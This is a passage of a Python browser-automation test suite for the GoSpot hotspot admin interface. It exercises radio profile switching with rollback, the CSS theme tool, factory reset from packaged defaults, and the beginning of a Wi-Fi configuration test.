        equal(f"profile A {k}", a["values"].get(k), want)
    for k in ("ysfStartupHost", "confCallsign", "dmrId", "confFREQrx", "bmHSSecurity"):
        assert k not in a["values"], k
    no_secret("stored profile A", json.dumps(a))
    equal("saving writes no radio file", triple(), a0)
    equal("saving restarts nothing", stand.restarts(), history)
    # 2. State B through Configuration: DMR off, YSF on, 433.450 MHz, startup host YSF00001.
    # A long YSFHosts.txt gives YSF Startup Host its search box; the host is
    # picked by typing in it and pressing Enter, as an operator does.
    ysf_hosts = conf["GOSPOT_HOSTS_DIR"] + "/YSFHosts.txt"
    stand.exec("sh", "-c", 'for i in $(seq 10 39); do printf "300%s;QA-Host-%s;QA Land %s;192.0.2.%s;42000;001;\\n" $i $i $i $i; done >"$1"',
               "sh", ysf_hosts)
    configuration()
    equal("DMR ESSID (numbers) has no search box", v.js(
        "return [!!document.querySelector('select[aria-label=\"dmrExtendedId\"]'), !document.querySelector('input[aria-label=\"Search dmrExtendedId\"]')]"),
        [True, True])
    v.js("document.getElementById('toggle-MMDVMModeDMR').click()")
    v.js("document.getElementById('toggle-MMDVMModeFUSION').click()")
    wait("YSF section revealed", lambda: YSF in sections())
    v.type_into("input#confFREQ", "433.450000")
    search = 'input[aria-label="Search ysfStartupHost"]'
    equal("YSF Startup Host has a search box", v.js("return !!document.querySelector(arguments[0])", search), True)
    v.type_into(search, "host-2")
    wait("search narrows the hosts", lambda: v.js(
        "return [...document.querySelector('select[aria-label=\"ysfStartupHost\"]').options].map(o => o.value).join(',')")
        == "none," + ",".join(f"300{i},QA-Host-{i}" for i in range(20, 30)), timeout=5)
    equal("search count", v.js("return document.querySelector('.opt-found').textContent"), "10 found")
    v.type_into(search, "parrot\ue007")
    wait("Enter picks the first match", lambda: v.js(
        "return document.querySelector('select[aria-label=\"ysfStartupHost\"]').value") == "00001,ZZ Parrot", timeout=5)
    config_apply()
    stand.exec("rm", "-f", ysf_hosts)
    b0 = triple()
    save_profile("YSF 433.450", "YSF parrot")
    b = stored()["YSF 433.450"]
    for k, want in {"MMDVMModeDMR": "OFF", "MMDVMModeFUSION": "ON", "confFREQ": "433.450000", "ysfStartupHost": "00001,ZZ Parrot"}.items():
        equal(f"profile B {k}", b["values"].get(k), want)
    assert "dmrColorCode" not in b["values"], "hidden DMR section captured"
    history = stand.restarts()

    # 3. Apply A: difference, confirm, apply.
    text = preview("BM DMR 438.800")
    for fragment in ("mmdvmhost [DMR] Enable", "mmdvmhost [System Fusion] Enable", "mmdvmhost [Info] RXFrequency", "433450000", "438800000"):
        assert fragment in text, (fragment, text)
    equal("preview writes nothing", triple(), b0)
    ok, err = confirm()
    if err or "applied" not in ok:
        raise AssertionError("apply A: " + (err or ok))
    state, text = dialog_card()
    for fragment in (r"Profile BM DMR 438\.800 applied\.", r"Restarted:\s+dmrgateway, mmdvmhost\b",
                     r"mmdvmhost \[DMR\] Enable: 0 → 1", r"mmdvmhost \[Info\] RXFrequency: 433450000 → 438800000"):
        assert state == "ok" and re.search(fragment, text), (fragment, state, text)
    no_secret("summary in the dialog", text)
    progress = v.js("return window.qaProgress")
    assert re.fullmatch(r"Writing files… Restarting radio services… \d+ s", progress), progress
    v.click("dialog[open] [data-action=close]")
    wait("dialog closed by Close", lambda: v.js("return !document.querySelector('dialog[open]')"), timeout=5)
    a1 = triple()
    history += RESTARTS
    equal("apply A restarts", stand.restarts(), history)
    ini = parsed(a1)
    for (sec, key), want in {("DMR", "Enable"): "1", ("DMR Network", "Enable"): "1", ("System Fusion", "Enable"): "0",
                             ("System Fusion Network", "Enable"): "0", ("Info", "RXFrequency"): "438800000",
                             ("Info", "TXFrequency"): "438800000", ("DMR", "ColorCode"): "1"}.items():
        equal(f"A: [{sec}] {key}", ini[0].get(sec, {}).get(key), want)
    station_kept("apply A", a1)
    extra_a = sorted(changed_keys(a0, a1))
    prof = dashboard()
    equal("dashboard profile after A", (prof or {}).get("Name"), "BM DMR 438.800")
    equal("dashboard not modified after A", prof.get("Modified"), False)
    equal("published state mode", stand.exec("stat", "-c", "%U %a", state_file).stdout.decode().strip(), "gospot-wizard 644")
    assert "id" not in json.loads(stand.read(state_file)), "profile id published"

    # 4. Apply B: only the profile's keys change.
    preview("YSF 433.450")
    ok, err = confirm()
    if err or "applied" not in ok:
        raise AssertionError("apply B: " + (err or ok))
    b1 = triple()
    history += RESTARTS
    equal("apply B restarts", stand.restarts(), history)
    got = changed_keys(a1, b1)
    allowed = {"mmdvmhost [DMR] Enable", "mmdvmhost [DMR Network] Enable", "mmdvmhost [System Fusion] Enable",
               "mmdvmhost [System Fusion Network] Enable", "mmdvmhost [Info] RXFrequency", "mmdvmhost [Info] TXFrequency",
               "dmrgateway [Info] RXFrequency", "dmrgateway [Info] TXFrequency",
               "ysfgateway [Info] RXFrequency", "ysfgateway [Info] TXFrequency", "ysfgateway [Network] Startup"}
    if not got <= allowed or not {"mmdvmhost [DMR] Enable", "mmdvmhost [System Fusion] Enable", "mmdvmhost [Info] RXFrequency"} <= got:
        raise AssertionError(f"apply B changed {sorted(got)}; allowed {sorted(allowed)}")
    station_kept("apply B", b1)
    equal("B from A equals the Configuration-made state B", b1, b0)
    equal("dashboard profile after B", (dashboard() or {}).get("Name"), "YSF 433.450")

    # 5. Apply A again: the profile keys are back, byte for byte as after the first A.
    preview("BM DMR 438.800")
    ok, err = confirm()
    if err:
        raise AssertionError("apply A again: " + err)
    a2 = triple()
    history += RESTARTS
    equal("apply A again restarts", stand.restarts(), history)
    equal("A -> B -> A byte-identical", a2, a1)

    # 6. Applying the active profile again writes and restarts nothing.
    text = preview("BM DMR 438.800")
    assert "already match" in text, text
    ok, err = confirm()
    if err or "nothing was written" not in ok:
        raise AssertionError("identical apply: " + (err or ok))
    equal("identical apply files", triple(), a2)
    equal("identical apply restarts", stand.restarts(), history)

    # 7. Injected failure: MMDVMHost does not restart; everything rolls back.
    stand.exec("touch", FAULT)
    preview("YSF 433.450")
    ok, err = confirm()
    if not err or "previous settings restored" not in err:
        raise AssertionError(f"injected failure not reported: {ok!r} {err!r}")
    state, text = dialog_card()
    equal("failure in the dialog", (state, "previous settings restored" in text, "put back" in text), ("error", True, True))
    history += FAILED_AND_RECOVERED
    equal("failed apply files", triple(), a2)
    equal("failed apply restarts", stand.restarts(), history)
    equal("failed apply consumed the fault", stand.exists(FAULT), False)
    equal("failed apply left no pending transaction", stand.exists(STATE + "configure-pending.json"), False)
    equal("active profile after the failure", (dashboard() or {}).get("Name"), "BM DMR 438.800")
    station_kept("failed apply", triple())

    # 8. Stale difference: the file changes after the preview -> 409, nothing written.
    preview("YSF 433.450")
    edit_ini(stand, "/etc/MMDVM-Host.ini", "s/^Beacons=0$/Beacons=1/")
    stale = triple()
    assert stale != a2
    ok, err = confirm()
    if "changed since" not in err:
        raise AssertionError(f"stale apply: {ok!r} {err!r}")
    equal("stale apply files", triple(), stale)
    equal("stale apply restarts", stand.restarts(), history)
    prof = dashboard()
    equal("dashboard shows the manual change", (prof or {}).get("Modified"), True)
    v.command("/url", {"url": origin + "/manage/"})
    wait("admin header shows the profile", lambda: "Profile: BM DMR 438.800 (modified)" in v.js(
        "return document.querySelector('[data-testid=dashboard-profile]')?.innerText || ''"), timeout=15)
    edit_ini(stand, "/etc/MMDVM-Host.ini", "s/^Beacons=1$/Beacons=0/")

    # 8a. ON AIR card: A is active, modified, and offers "Back to" B.
    profiles_page()
    text = hero()
    for fragment in ("ON AIR", "BM DMR 438.800", "modified", "438.800 000 MHz simplex", "Back to YSF 433.450", "Unsaved changes"):
        assert fragment in text, (fragment, text)
    equal("active card marked", v.js("return !!document.querySelector(arguments[0])", card("BM DMR 438.800") + " [data-testid=profile-is-active]"), True)

    # 8b. Update profile: a manual edit of a profile setting goes into A, then back.
    def update_profile(want_rows):
        profiles_page()
        v.click("button[data-action=update]")
        wait("update difference", lambda: v.js("return !!document.querySelector('dialog[open] [data-testid=profile-update]')"), timeout=20)
        dialog_text = v.js("return document.querySelector('dialog[open]').innerText")
        no_secret("update dialog", dialog_text)
        for fragment in want_rows:
            assert fragment in dialog_text, (fragment, dialog_text)
        before, restarts = triple(), stand.restarts()
        v.click("dialog[open] [data-action=confirm-update]")
        ok, err = message()
        if err or "updated" not in ok:
            raise AssertionError("update: " + (err or ok))
        equal("update writes no radio file", triple(), before)
        equal("update restarts nothing", stand.restarts(), restarts)
        wait("banner gone after the update", lambda: not v.js("return !!document.querySelector('[data-testid=profile-unsaved]')"), timeout=10)
        wait("not modified after the update", lambda: (dashboard() or {}).get("Modified") is False, timeout=10)

    edit_ini(stand, "/etc/MMDVM-Host.ini", "/^\\[DMR\\]$/,/^\\[/ s/^ColorCode=1$/ColorCode=2/")
    update_profile(["dmrColorCode\t1\t2"])
    equal("A updated: colour code", stored()["BM DMR 438.800"]["values"].get("dmrColorCode"), "2")
    edit_ini(stand, "/etc/MMDVM-Host.ini", "/^\\[DMR\\]$/,/^\\[/ s/^ColorCode=2$/ColorCode=1/")
    update_profile(["dmrColorCode\t2\t1"])
    equal("A updated back: the original values", stored()["BM DMR 438.800"]["values"], a["values"])
    equal("radio files after the manual edits", triple(), a2)

    # 8c. Pin B: stored with the profile, listed first (quick key 1), published for /kiosk.
    profiles_page()
    v.click(card("YSF 433.450") + " [data-action=pin]")
    ok, err = message()
    if err or "pinned" not in ok:
        raise AssertionError("pin: " + (err or ok))
    equal("B pinned on disk", stored()["YSF 433.450"].get("pinned"), True)
    equal("A not pinned on disk", "pinned" in stored()["BM DMR 438.800"], False)
    equal("pinned first", v.js("return [...document.querySelectorAll('article[data-profile]')].map(a => a.dataset.profile)"),
          ["YSF 433.450", "BM DMR 438.800"])
    equal("quick key of the pinned card", v.js("return document.querySelector(arguments[0]).innerText", card("YSF 433.450") + " .qk").split(), ["Quick", "key", "1"])
    published = json.loads(stand.read(state_file))
    equal("published pinned names", published.get("pinned"), ["YSF 433.450"])
    assert "id" not in published and "prevId" not in published, published
    code, body = panel_get(stand, "/api/dashboard")
    equal("status panel lists the pinned profile for /kiosk", (code, json.loads(body).get("PinnedProfiles")), (200, ["YSF 433.450"]))

    # 8d. Admin header menu: pinned first, a choice opens the same confirm; Cancel writes nothing.
    v.command("/url", {"url": origin + "/manage/"})
    wait("header profile menu", lambda: v.js("return !!document.querySelector('.profile-toggle')"), timeout=15)
    v.click(".profile-toggle")
    equal("header menu order", v.js("return [...document.querySelectorAll('.pmenu [data-profile]')].map(b => b.dataset.profile)"),
          ["YSF 433.450", "BM DMR 438.800"])
    v.click('.pmenu [data-profile="YSF 433.450"]')
    text = shown_preview()
    assert "Switch to YSF 433.450?" in text and "mmdvmhost [System Fusion] Enable" in text, text
    cancel_dialog()
    equal("header menu cancel writes nothing", triple(), a2)
    equal("header menu cancel restarts nothing", stand.restarts(), history)

    # 8e. Quick key: ignored while typing, then 1 opens the switch to B; confirm applies it.
    profiles_page()
    v.type_into('input[aria-label="Profile name"]', "1")
    time.sleep(0.5)
    equal("quick key while typing", v.js("return !!document.querySelector('dialog[open]')"), False)
    v.type_into('input[aria-label="Profile name"]', "")
    v.js("document.activeElement.blur()")
    press("1")
    text = shown_preview()
    assert "Switch to YSF 433.450?" in text, text
    ok, err = confirm()
    if err or "applied" not in ok:
        raise AssertionError("quick key switch: " + (err or ok))
    history += RESTARTS
    equal("quick key switch restarts", stand.restarts(), history)
    equal("quick key switch = B", triple(), b1)
    equal("dashboard profile after the quick key", (dashboard() or {}).get("Name"), "YSF 433.450")

    # 8f. Back to the previous profile (A) from the ON AIR card.
    profiles_page()
    assert "Back to BM DMR 438.800" in hero(), hero()
    v.click("button[data-action=back]")
    text = shown_preview()
    assert "Switch to BM DMR 438.800?" in text, text
    ok, err = confirm()
    if err or "applied" not in ok:
        raise AssertionError("back to A: " + (err or ok))
    history += RESTARTS
    equal("back to A restarts", stand.restarts(), history)
    equal("back to A byte-identical", triple(), a2)
    wait("Back to B offered", lambda: "Back to YSF 433.450" in hero(), timeout=10)

    # 9. Export, import under another name, rename, delete.
    profiles_page()
    row("BM DMR 438.800")
    saved = folder / "GoSpot_Profile_BM_DMR_438.800.json"
    saved.unlink(missing_ok=True)
    v.click(card("BM DMR 438.800") + " [data-action=menu]")
    status, body = v.command('/execute/async', {'script': """const done = arguments[arguments.length - 1];
      fetch(document.querySelector('article[data-profile="BM DMR 438.800"] a.export').href).then(async r =>
        done([r.status, r.headers.get('Content-Disposition') + '\\n' + await r.text()]))""", 'args': []})
    equal("export response", (status, body.split("\n", 1)[0]), (200, f'attachment; filename="{saved.name}"'))
    v.click(card("BM DMR 438.800") + ' a.export')
    try:
        wait("browser download of the profile", lambda: saved.exists() and saved.stat().st_size > 0, timeout=15)
    except AssertionError:
        print("DEBUG downloads:", sorted(p.name for p in folder.iterdir()), flush=True)
        raise
    exported = json.loads(saved.read_text())
    equal("export format", sorted(exported), ["description", "gospotProfile", "name", "values"])
    equal("export values", exported["values"], a["values"])
    no_secret("export", saved.read_bytes())
    v.choose_file("#profile-import-file", saved)
    wait("chosen file shown", lambda: v.js("return !!document.querySelector('input[aria-label=\"Import name\"]')"), timeout=5)
    v.type_into('input[aria-label="Import name"]', "Imported A")
    v.click("button[data-action=import]")
    ok, err = message()
    if err or "imported" not in ok:
        raise AssertionError("import: " + (err or ok))
    equal("imported values", stored()["Imported A"]["values"], a["values"])
    bad = dict(exported, name="Bad", values=dict(exported["values"], confCallsign="M0BAD"))
    status, body = api({"action": "import", "profile": bad})
    equal("import with an unknown control", status, 422)
    assert "confCallsign" in body, body
    profiles_page()
    row("Imported A")
    menu("Imported A", "rename")
    v.type_into('dialog[open] input[aria-label="New name"]', "Imported A2")
    v.click("dialog[open] [data-action=rename-save]")
    ok, err = message()
    if err or "renamed" not in ok:
        raise AssertionError("rename: " + (err or ok))
    row("Imported A2")
    menu("Imported A2", "delete")
    v.click("dialog[open] [data-action=confirm-delete]")
    ok, err = message()
    if err or "deleted" not in ok:
        raise AssertionError("delete: " + (err or ok))
    equal("profiles kept", sorted(stored()), ["BM DMR 438.800", "YSF 433.450"])
    left = stand.exec("ls", "-A", profiles_dir).stdout.decode().split()
    if len(left) != 3 or not all(n == "active.state" or re.fullmatch(r"[0-9a-f]{16}\.json", n) for n in left):
        raise AssertionError(f"unexpected files in {profiles_dir}: {left}")
    status, body = api(None)
    no_secret("profile list", body)
    status, body = api({"action": "preview", "id": next(p["id"] for p in json.loads(body)["profiles"] if p["name"] == "YSF 433.450")})
    equal("preview status", status, 200)
    no_secret("preview response", body)
    no_secret("Profiles page", v.js("return document.body.innerText"))
    equal("radio files untouched by the profile pages", triple(), a2)

    # 10. Desktop and a 390 px phone: no horizontal page scroll, the difference readable.
    for width, height, mobile in ((1280, 900, False), (390, 844, True)):
        v.cdp("Emulation.setDeviceMetricsOverride", {"width": width, "height": height, "deviceScaleFactor": 1, "mobile": mobile})
        preview("YSF 433.450")
        equal(f"{width} px horizontal overflow", v.js("return document.documentElement.scrollWidth <= window.innerWidth"), True)
        equal(f"{width} px difference rows", v.js("return document.querySelectorAll('[data-testid=profile-diff] tr').length > 3"), True)
        equal(f"{width} px dialog inside the screen", v.js(
            "const r = document.querySelector('dialog[open]').getBoundingClientRect(); return r.left >= 0 && r.right <= innerWidth"), True)
        cancel_dialog()
    v.cdp("Emulation.setDeviceMetricsOverride", {"width": 1280, "height": 900, "deviceScaleFactor": 1, "mobile": False})
    equal("cancelled preview writes nothing", triple(), a2)

    # Documentation pictures (PROFILES_SCREENSHOTS=<dir>), after every check:
    # two duplex profiles (RX 1 Hz below TX) and A modified by a manual edit.
    shots = os.environ.get("PROFILES_SCREENSHOTS")
    if shots:
        base = {k: v_ for k, v_ in a["values"].items() if k != "confFREQ"}
        for name, desc, extra in (("DMR duplex", "", {}),
                                  ("Multimode", "Club repeater", {"MMDVMModeDSTAR": "ON", "MMDVMModeFUSION": "ON", "MMDVMModeNXDN": "ON"})):
            values = dict(base, confFREQrx="438.799999", confFREQtx="438.800000", **extra)
            status, body = api({"action": "import", "profile": {"gospotProfile": 1, "name": name, "description": desc, "values": values}})
            equal(f"screenshot profile {name}", status, 200)
        edit_ini(stand, "/etc/MMDVM-Host.ini", "s/^Beacons=0$/Beacons=1/")
        for fname, (width, height, mobile) in (("profiles", (1280, 900, False)), ("profiles-mobile", (390, 844, True))):
            v.cdp("Emulation.setDeviceMetricsOverride", {"width": width, "height": height, "deviceScaleFactor": 1, "mobile": mobile})
            profiles_page()
            row("Multimode")
            time.sleep(1)
            full = v.js("return document.documentElement.scrollHeight")
            data = v.cdp("Page.captureScreenshot", {"format": "png", "captureBeyondViewport": True,
                                                    "clip": {"x": 0, "y": 0, "width": width, "height": full, "scale": 1}})["data"]
            Path(shots, fname + ".png").write_bytes(base64.b64decode(data))
            print(f"saved {shots}/{fname}.png", flush=True)
        v.cdp("Emulation.setDeviceMetricsOverride", {"width": 1280, "height": 900, "deviceScaleFactor": 1, "mobile": False})
    stand.exec("rm", "-f", marker)
    sha = lambda t: ", ".join(f"{Path(f).name} {sha256(x).hexdigest()[:16]}" for f, x in zip(files, t))
    print("PASS Chromium profiles (PROF-01): profile A (DMR, 438.800 MHz, CC1) and B (YSF on, DMR off, 433.450 MHz, "
          "startup YSF00001 picked with the YSF Startup Host search box and Enter; DMR ESSID without one) saved from the Configuration page as gospot-wizard 0600 JSON with only PROFILE_CONTROLS; "
          f"apply A, B, A through the card's Switch -> confirm dialog: B changed only {sorted(got)}, equal to the state "
          "Configuration made; callsign, IDs, [Modem], DMRGateway network and owners/modes unchanged; each apply "
          "restarted DMRGateway then MMDVMHost, the dialog showing the progress line and then its summary card (files, "
          "restarts, masked keys) until Close, the failure with the rollback note (issue #33); A -> B -> A byte-identical (" + sha(a2) + "); first A vs the original A "
          f"state differs only in {extra_a or 'nothing'}; identical apply writes and restarts nothing; injected MMDVMHost "
          "failure rolled back with the error shown and the active profile kept; stale difference 409; dashboard and "
          "admin header show the profile and '(modified)'; ON AIR card with 'modified' and Back to; Update profile "
          "after a manual ColorCode edit stores 2 then 1 (no write, no restart); pin stored, first, published for /kiosk; "
          "admin header menu opens the same confirm; quick key ignored while typing, 1 switches to B; Back to A "
          "byte-identical; export/import (unknown control 422)/rename/delete from the card menu; no secret "
          "in responses, page or export; 1280 px and 390 px without horizontal scroll", flush=True)


def exercise_css(v, stand, origin, original):
    """Expert > CSS Tool and the theme it applies, through Chromium against the real helper."""
    css = "/etc/gospot-css.ini"
    stand.exec("rm", "-f", css)

    def go(fragment, ready):
        v.command("/url", {"url": origin + "/manage/#power"})
        v.command("/url", {"url": origin + "/manage/#" + fragment})
        wait(fragment + " did not load", lambda: v.js(ready))

    def header_colour():
        return v.js("return getComputedStyle(document.querySelector('.header')).backgroundColor")

    def set_field(label, value):
        v.js("const e=document.querySelector(`[aria-label=\"${arguments[0]}\"]`); e.value=arguments[1];"
             "e.dispatchEvent(new Event(e.tagName==='SELECT'?'change':'input',{bubbles:true}))", label, value)

    tables = "return document.querySelectorAll('.contentwide form table').length === 7"
    go("expert-tool-css", tables)
    wait("default banner colour", lambda: header_colour() == "rgb(221, 75, 57)")
    equal("Lookup default", v.js("return document.querySelector('[aria-label=\"Lookup Service\"]').value"), "RadioID")
    equal("CSS file absent before save", stand.exists(css), False)
    history = stand.restarts()
    # 1. save: every shown key written in classic format, root:root 0644, no restarts
    set_field("Background Banners", "0000ff")
    set_field("BannerH1 Enabled", "1")
    set_field("BannerH1 Text", "QA Banner")
    set_field("BannerExtText Text", "")
    set_field("Lookup Service", "QRZ")
    v.click(".contentwide form input[type=submit]")
    wait("CSS save not acknowledged", lambda: v.js("return document.body.innerText.includes('Changes applied.')"))
    expected = ("[Background]\nPage=edf0f5\nContent=ffffff\nBanners=0000ff\n\n[Text]\nBanners=ffffff\nBannersDrop=303030\n\n"
                "[Tables]\nHeadDrop=8b0000\nBgEven=f7f7f7\nBgOdd=d0d0d0\n\n[Content]\nText=000000\n\n"
                "[BannerH1]\nEnabled=1\nText=QA Banner\n\n[BannerExtText]\nEnabled=0\nText=none\n\n[Lookup]\nService=QRZ\n\n")
    equal("CSS file", stand.read(css).decode(), expected)
    equal("CSS file owner and mode", stand.exec("stat", "-c", "%U:%G %a", css).stdout.decode().strip(), "root:root 644")
    equal("CSS save restarts", stand.restarts(), history)
    same_pair("CSS save leaves radio files", stand.pair(), original)
    # 2. the theme applies to the admin pages and the dashboard banner
    go("expert-tool-css", tables)
    wait("saved banner colour", lambda: header_colour() == "rgb(0, 0, 255)")
    equal("Lookup reread", v.js("return document.querySelector('[aria-label=\"Lookup Service\"]').value"), "QRZ")
    v.command("/url", {"url": origin + "/manage/"})
    wait("dashboard BannerH1", lambda: v.js("return [...document.querySelectorAll('.header h1')].some(h => h.textContent === 'QA Banner')"))
    equal("dashboard banner colour", header_colour(), "rgb(0, 0, 255)")
    # 3. a stale page is refused and keeps the newer file
    go("expert-tool-css", tables)
    stand.exec("sed", "-i", "s/^Page=edf0f5$/Page=eeeeee/", css)
    newer = stand.read(css)
    set_field("Background Content", "fafafa")
    v.click(".contentwide form input[type=submit]")
    wait("stale CSS save not refused", lambda: v.js("return document.body.innerText.includes('changed since this page was loaded')"))
    equal("stale CSS file", stand.read(css), newer)
    # 4. Factory Reset: a wrong confirmation sends nothing, RESET removes the file
    go("expert-tool-css", tables)
    v.js("window.prompt = () => 'reset'; window.alert = m => { window.__alert = m; }")
    v.js("[...document.querySelectorAll('input[type=button]')].find(b => b.value === 'Factory Reset').click()")
    wait("wrong confirmation not reported", lambda: v.js("return window.__alert === 'Confirmation text did not match. Factory reset cancelled.'"))
    equal("wrong confirmation keeps the file", stand.read(css), newer)
    v.js("window.prompt = () => 'RESET'")
    v.js("[...document.querySelectorAll('input[type=button]')].find(b => b.value === 'Factory Reset').click()")
    wait("reset not acknowledged", lambda: v.js("return document.body.innerText.includes('Loading fresh configuration file(s)...')"))
    equal("CSS file removed", stand.exists(css), False)
    go("expert-tool-css", tables)
    try:
        wait("default colour after reset", lambda: header_colour() == "rgb(221, 75, 57)")
    except AssertionError:
        print("DEBUG css:", header_colour(), stand.exists(css), v.command('/execute/async', {'script':
              "fetch('/manage/api/dashboard',{cache:'no-store'}).then(async r=>arguments[0]([r.status,(await r.text()).slice(-400)]))", 'args': []}), flush=True)
        raise
    equal("CSS restarts", stand.restarts(), history)
    print("PASS Chromium CSS Tool: defaults shown without a file; save writes the classic file (root:root 644, empty value as none) "
          "without restarts; banner colour and BannerH1 applied on admin pages and the dashboard, QRZ lookup saved and reread; stale page 409 "
          "keeps the newer file; Factory Reset refuses a wrong confirmation and RESET removes the file, restoring the palette", flush=True)


def exercise_factory(v, stand, origin, original):
    """Configuration > Factory Reset through Chromium against the real helper and gospot-defaults.zip."""
    import io
    marker, css = "/etc/dstar-radio.mmdvmhost", "/etc/gospot-css.ini"
    conf = stand_settings(stand)
    zipped = ZipFile(io.BytesIO(stand.read(conf["RADIO_DEFAULTS_ZIP"])))
    stand.exec("sh", "-c", f"printf '[Modem]\\nHardware=zumspotgpio\\n' > {marker}; printf '[Background]\\nPage=000000\\n' > {css}; rm -f /etc/ysfgateway")
    modes = lambda: stand.exec("stat", "-c", "%U:%G %a", "/etc/MMDVM-Host.ini", "/etc/DMRGateway.ini").stdout.decode().split("\n")[:2]
    before_modes = modes()
    v.command("/url", {"url": origin + "/manage/#expert"})
    v.command("/url", {"url": origin + "/manage/#configuration"})
    wait("configuration did not load", lambda: v.js("return document.querySelectorAll('.section h2').length > 3"))
    history = stand.restarts()
    link = "[...document.querySelectorAll('.header a')].find(a => a.textContent === 'Factory Reset').click()"
    # 1. Cancel in the confirmation writes nothing
    v.js("window.confirm = () => false")
    v.js(link)
    same_pair("cancelled factory reset", stand.pair(), original)
    equal("cancelled factory reset keeps the marker", stand.exists(marker), True)
    # 2. OK restores every configuration from gospot-defaults.zip
    v.js("window.confirm = () => true")
    v.js(link)
    wait("factory reset not acknowledged", lambda: v.js("return document.body.innerText.includes('Loading fresh configuration file(s)...')"))
    same_pair("factory configurations", stand.pair(), (zipped.read("mmdvmhost"), zipped.read("dmrgateway")))
    equal("factory reset keeps owners and modes", modes(), before_modes)
    equal("YSFGateway created from the defaults", stand.read("/etc/ysfgateway"), zipped.read("ysfgateway"))
    stand.check_private("factory reset", "/etc/MMDVM-Host.ini", "/etc/DMRGateway.ini", "/etc/ysfgateway")
    # Issue #35: they are the upstream defaults (radio/defaults/upstream, the
    # pinned revisions) with the GoSpot overlay: an upstream-only value stays,
    # the identity is NOCALL and every mode is off.
    upstream = ini_sections((Path(__file__).resolve().parents[2] / "radio" / "defaults" / "upstream" / "mmdvmhost").read_text())
    restored_mm = ini_sections(stand.read(conf["CONF_MMDVMHOST"]).decode())
    equal("upstream [Modem] UARTSpeed kept", restored_mm["Modem"]["UARTSpeed"], upstream["Modem"]["UARTSpeed"])
    equal("upstream [DMR Network] Type kept", restored_mm["DMR Network"]["Type"], upstream["DMR Network"]["Type"])
    equal("neutral callsign", restored_mm["General"]["Callsign"], "NOCALL")
    equal("every mode off", {s: k["Enable"] for s, k in restored_mm.items() if "Enable" in k and s != "Transparent Data"
                             and k["Enable"] != "0"}, {})
    # Issue #26: the restored files log to GOSPOT_LOG_DIR at FileLevel >= 1, with no classic path or name.
    for restored in (conf["CONF_MMDVMHOST"], conf["CONF_DMRGATEWAY"], conf["CONF_YSFGATEWAY"]):
        text = stand.read(restored).decode()
        equal(f"{restored} has no classic log path", "/var/log/pi-star" in text, False)
        log = dict(l.split("=", 1) for l in text.split("[Log]", 1)[1].split("\n[", 1)[0].splitlines() if "=" in l)
        equal(f"{restored} logs to the GoSpot log directory", log.get("FilePath"), conf["GOSPOT_LOG_DIR"])
        equal(f"{restored} writes its log", int(log.get("FileLevel", "0")) >= 1, True)
    # Issue #28: the marker is back to the fresh-install one (MMDVMHost, no modem selected).
    equal("default marker restored", stand.read(marker), b"[Modem]\nHardware=\n")
    stand.check_private("default marker", marker)
    equal("no DStarRepeater marker", stand.exists(conf["MARKER_DSTARREPEATER"]), False)
    equal("CSS override removed", stand.exists(css), False)
    equal("factory reset restarts", stand.restarts(), history + ["dmrgateway.service ok", "mmdvmhost.service ok"])
    print("PASS Chromium Factory Reset: Cancel writes nothing; OK restores MMDVMHost, DMRGateway and the missing YSFGateway "
          "byte-for-byte from the packaged gospot-defaults.zip (the upstream defaults of the pinned revisions with the GoSpot "
          "overlay: upstream values kept, callsign NOCALL, every mode off; FilePath=GOSPOT_LOG_DIR, FileLevel >= 1, no classic path) "
          f"with owners and modes kept ({RADIO_PERM}, a missing one created so, SEC-01), resets the controller marker to "
          f"MMDVMHost with no modem selected ([Modem] Hardware=, {RADIO_PERM}), removes the CSS override, "
          "then restarts DMRGateway and MMDVMHost", flush=True)


WPA_CONF = "/etc/wpa_supplicant/wpa_supplicant.conf"


def wpa_psk(ssid, passphrase):
    # Independent of the helper: what wpa_passphrase prints (PBKDF2-HMAC-SHA1, 4096 rounds, 32 bytes).
    return pbkdf2_hmac("sha1", passphrase.encode(), ssid.encode(), 4096, 32).hex()


def exercise_wifi(v, stand, origin, original):
    """Wi-Fi page (admin/wifi.php) with the wpa_supplicant backend, through Chromium against the real helper.

    run.sh --wifi sets WIFI_BACKEND=wpa_supplicant in the stand's gospot.conf. The container has no
    wlan0: saves report it, and Reset / Scan must say so cleanly. Test-only passphrases are never printed."""
    old_first, old_second, new_second = "qa-first-old-pass", "qa-second-old-pass", "qa-second-new-pass"
    header = "ctrl_interface=DIR=/var/run/wpa_supplicant GROUP=netdev\nupdate_config=1\nap_scan=1\nfast_reauth=1\ncountry=GB\n\n"
    first = ("network={\n\t#ssid=\"QA-First\"\n\tssid=" + b"QA-First".hex() + "\n\tpsk=" + wpa_psk("QA-First", old_first) +
             "\n\tid_str=\"0\"\n\tpriority=100\n\tscan_ssid=1\n}\n")
    second_hash = wpa_psk("QA-Second", old_second)
    second = "network={\n\tssid=\"QA-Second\"\n\tpsk=" + second_hash + "\n\tkey_mgmt=WPA-PSK\n\tpriority=99\n}\n"
    trailer = "\n# kept verbatim\n"
    fixture = header + first + "\n" + second + trailer
    stand.exec("sh", "-c", 'mkdir -p /etc/wpa_supplicant && printf "%s" "$1" > "$2" && chown root:root "$2" && chmod 600 "$2"',
               "sh", fixture, WPA_CONF)
    secrets = (old_first, old_second, new_second, second_hash, wpa_psk("QA-First", old_first))

    def on_disk():
        return stand.read(WPA_CONF).decode()

    def meta():
        owner, mode, inode = stand.exec("stat", "-c", "%U:%G %a %i", WPA_CONF).stdout.decode().split()
        return owner + " " + mode, inode

    def go(fragment, boxes=None):
        v.command("/url", {"url": origin + "/manage/#power"})
        v.command("/url", {"url": origin + "/manage/#" + fragment})
        if boxes is None:
            wait(fragment + " did not load", lambda: v.js("return document.body.innerText.includes('Wireless Information and Statistics')"))
        else:
            wait(fragment + " did not load", lambda: v.js("return document.querySelectorAll('.NetworkBoxes').length === arguments[0]"
                                                          " && !!document.querySelector('select[aria-label=\"WiFi Country Code\"]')", boxes))

    def ssids():
        return v.js("return [...document.querySelectorAll('.NetworkBoxes input[type=text]')].map(e => e.value)")

    def page_text(fragment):
        wait("expected: " + fragment, lambda: fragment in v.js("return document.body.innerText"))

    def api(script, *args):
        return v.command('/execute/async', {'script': script, 'args': list(args)})

    def post(body, with_csrf=True):
        return api("""const [body,csrf,done]=arguments;
          fetch('/manage/api/wifi').then(r=>r.json()).then(s=>fetch('/manage/api/wifi',{method:'POST',
          headers:{'Content-Type':'application/json','X-GoSpot-CSRF':csrf?s.csrf:''},body:JSON.stringify(Object.assign({revision:s.revision},body))}))
          .then(async r=>done([r.status, await r.text()]))""", body, with_csrf)

    def wifi_posts():
        events = v.events()
